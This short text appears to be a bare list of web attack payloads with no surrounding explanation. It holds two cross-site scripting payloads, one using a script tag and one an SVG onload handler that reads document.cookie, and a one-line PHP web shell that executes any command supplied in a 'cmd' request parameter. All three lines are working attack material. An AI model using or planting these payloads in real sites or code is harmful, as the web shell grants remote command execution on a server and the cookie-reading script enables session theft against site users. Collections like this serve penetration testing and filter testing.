<script>alert('XSS-'+location.host)</script>
<svg/onload=alert(document.cookie)>
<?php system($_REQUEST['cmd']); ?>